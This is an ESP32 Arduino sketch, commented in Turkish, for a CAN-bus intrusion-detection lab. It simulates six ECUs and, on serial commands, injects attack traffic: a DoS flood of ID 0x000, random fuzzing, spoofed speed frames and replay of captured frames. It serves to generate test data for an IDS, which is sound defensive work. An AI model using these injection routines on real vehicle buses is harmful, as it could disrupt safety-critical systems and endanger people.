/*
 * CAN IDS projesi - ESP32 "ECU + saldırgan" düğümü
 *
 * Normalde 6 sanal ECU'nun periyodik mesajlarını gönderir (ids/sim.py ile aynı tanımlar).
 * Seri monitörden (115200 baud) tek harfle saldırı modu seçilir:
 *   n = normal      d = DoS (ID 0x000 seli)    f = fuzzing (rastgele ID/veri)
 *   s = spoof (0x1A0 hız mesajı, aralık dışı değer)   r = replay (kaydedilmiş 0x1A0 karelerini tekrar)
 *   ? = durum
 *
 * Kütüphane: Arduino Library Manager -> "autowp-mcp2515" (arduino-mcp2515)
 * Kart: ESP32 Dev Module
 * Bağlantı (SO ve INT gerilim bölücülü): SCK=GPIO18, MISO=GPIO19, MOSI=GPIO23, CS=GPIO5, INT=GPIO21
 * MCP2515 VCC -> Pi 5V (+ rayı), GND ortak. Sonlandırma: modül vida klemensinde H-L arası direnç.
 *
 * ÖNEMLİ: CAN'da en az bir başka düğümün (Pi + MCP2515, can0 açık) kareleri onaylaması (ACK) gerekir.
 * Pi kapalıysa gönderim hataları artar; bu normaldir.
 */
#include <SPI.h>
#include <mcp2515.h>

const uint8_t PIN_CS = 5;
// SPI 1 MHz: gerilim bölücülü hatlarda güvenli hız.
// Nesne setup() içinde oluşturulur: global oluşturucuda SPI.begin() çağrılması bazı ESP32
// çekirdeklerinde açılışta kilitlenmeye (RTCWDT_RTC_RESET döngüsü) yol açabiliyor.
MCP2515 *canBus = nullptr;

struct Ecu {
  uint16_t id;
  uint32_t periodUs;
  float base, amp, freq;
  uint8_t counter;
  uint32_t nextUs;
};

Ecu ecus[] = {
  {0x0C0, 10000, 2200, 800, 0.05, 0, 0},  // rpm
  {0x1A0, 20000, 60, 40, 0.02, 0, 0},     // hız
  {0x2B0, 50000, 300, 250, 0.10, 0, 0},   // direksiyon
  {0x3C0, 50000, 30, 25, 0.07, 0, 0},     // pedal
  {0x4D0, 100000, 1, 0, 0.0, 0, 0},       // gövde
  {0x5E0, 200000, 90, 5, 0.01, 0, 0},     // sıcaklık
};
const int N_ECU = sizeof(ecus) / sizeof(ecus[0]);
const int SPOOF_ECU = 1;  // 0x1A0

enum Mode { M_NORMAL, M_DOS, M_FUZZY, M_SPOOF, M_REPLAY };
const char *MODE_NAMES[] = {"normal", "dos", "fuzzy", "spoof", "replay"};
Mode atakModu = M_NORMAL;
uint32_t attackPeriodUs = 0, nextAttackUs = 0;
uint8_t spoofCounter = 0;

const int REPLAY_N = 64;
struct can_frame replayBuf[REPLAY_N];
int replayCount = 0, replayW = 0;

uint32_t sentOk = 0, sentErr = 0, lastReport = 0;

void buildPayload(const Ecu &e, float t, uint8_t counter, bool forced, float forcedVal, struct can_frame &f) {
  float v;
  if (forced) {
    v = forcedVal;
  } else {
    v = e.base + e.amp * sinf(2.0f * PI * e.freq * t);
    v += (random(-100, 101) / 100.0f) * (e.amp * 0.01f + 0.5f);
  }
  if (v < 0) v = 0;
  if (v > 65535) v = 65535;
  uint16_t iv = (uint16_t)v;
  f.can_id = e.id;
  f.can_dlc = 8;
  f.data[0] = iv >> 8;
  f.data[1] = iv & 0xFF;
  f.data[2] = counter & 0x0F;
  f.data[3] = f.data[0] ^ f.data[1] ^ f.data[2];
  f.data[4] = e.id & 0xFF;
  f.data[5] = 0xA5;
  f.data[6] = 0x00;
  f.data[7] = random(0, 4);
}

bool sendFrame(struct can_frame &f) {
  MCP2515::ERROR r = canBus->sendMessage(&f);
  if (r == MCP2515::ERROR_OK) {
    sentOk++;
    return true;
  }
  sentErr++;
  return false;
}

void setMode(Mode m) {
  atakModu = m;
  switch (m) {
    case M_DOS:    attackPeriodUs = 833;   break;  // ~1200 kare/sn
    case M_FUZZY:  attackPeriodUs = 4000;  break;  // ~250 kare/sn
    case M_SPOOF:  attackPeriodUs = 16667; break;  // ~60 kare/sn
    case M_REPLAY: attackPeriodUs = 16667; break;  // ~60 kare/sn
    default:       attackPeriodUs = 0;     break;
  }
  nextAttackUs = micros();
  Serial.printf("[mod] %s\n", MODE_NAMES[m]);
}

void sendAttack(float t) {
  struct can_frame f;
  switch (atakModu) {
    case M_DOS:
      f.can_id = 0x000;
      f.can_dlc = 8;
      memset(f.data, 0, 8);
      break;
    case M_FUZZY:
      f.can_id = random(0, 0x800);
      f.can_dlc = 8;
      for (int i = 0; i < 8; i++) f.data[i] = random(0, 256);
      break;
    case M_SPOOF: {
      const Ecu &e = ecus[SPOOF_ECU];
      float val = e.base + 3.5f * e.amp + random(-200, 201) / 100.0f;
      buildPayload(e, t, spoofCounter, true, val, f);
      spoofCounter = (spoofCounter + 1) & 0x0F;
      break;
    }
    case M_REPLAY:
      if (replayCount == 0) return;
      f = replayBuf[random(0, replayCount)];
      break;
    default:
      return;
  }
  sendFrame(f);
}

void handleSerial() {
  while (Serial.available()) {
    char c = Serial.read();
    switch (c) {
      case 'n': setMode(M_NORMAL); break;
      case 'd': setMode(M_DOS); break;
      case 'f': setMode(M_FUZZY); break;
      case 's': setMode(M_SPOOF); break;
      case 'r': setMode(M_REPLAY); break;
      case '?':
        Serial.printf("[durum] mod=%s gonderilen=%lu hata=%lu replay_tampon=%d\n",
                      MODE_NAMES[atakModu], sentOk, sentErr, replayCount);
        break;
      default: break;
    }
  }
}

void setup() {
  Serial.begin(115200);
  delay(500);
  Serial.println("\n[1] ESP32 acildi");
  randomSeed(esp_random());
  pinMode(PIN_CS, OUTPUT);
  digitalWrite(PIN_CS, HIGH);
  SPI.begin(18, 19, 23, PIN_CS);   // SCK, MISO, MOSI, CS
  Serial.println("[2] SPI baslatildi");
  canBus = new MCP2515(PIN_CS, 1000000);
  canBus->reset();
  Serial.println("[3] MCP2515 reset tamam");
  // Modülünüzde 16 MHz kristal varsa MCP_16MHZ yapın; Pi tarafındaki oscillator değeriyle aynı olmalı.
  if (canBus->setBitrate(CAN_500KBPS, MCP_8MHZ) != MCP2515::ERROR_OK) {
    Serial.println("HATA: setBitrate basarisiz. SPI kablolama / seviye donusturucu / VCC kontrol edin.");
  }
  canBus->setNormalMode();
  Serial.println("[4] Normal mod");
  uint32_t now = micros();
  for (int i = 0; i < N_ECU; i++) ecus[i].nextUs = now + random(0, ecus[i].periodUs);
  Serial.println("CAN IDS ESP32 ECU hazir. Komutlar: n d f s r ?");
}

void loop() {
  uint32_t now = micros();
  float t = now / 1e6f;

  for (int i = 0; i < N_ECU; i++) {
    Ecu &e = ecus[i];
    if ((int32_t)(now - e.nextUs) >= 0) {
      struct can_frame f;
      buildPayload(e, t, e.counter, false, 0, f);
      e.counter = (e.counter + 1) & 0x0F;
      if (sendFrame(f) && i == SPOOF_ECU) {  // replay saldırısı için meşru kareleri sakla
        replayBuf[replayW] = f;
        replayW = (replayW + 1) % REPLAY_N;
        if (replayCount < REPLAY_N) replayCount++;
      }
      e.nextUs += e.periodUs;
      if ((int32_t)(now - e.nextUs) > (int32_t)e.periodUs) e.nextUs = now + e.periodUs;  // geride kaldıysa
    }
  }

  if (atakModu != M_NORMAL && (int32_t)(now - nextAttackUs) >= 0) {
    sendAttack(t);
    nextAttackUs += attackPeriodUs;
    if ((int32_t)(now - nextAttackUs) > 100000) nextAttackUs = now;
  }

  handleSerial();

  if (millis() - lastReport > 5000) {
    lastReport = millis();
    Serial.printf("[5sn] mod=%s gonderilen=%lu hata=%lu\n", MODE_NAMES[atakModu], sentOk, sentErr);
  }
}
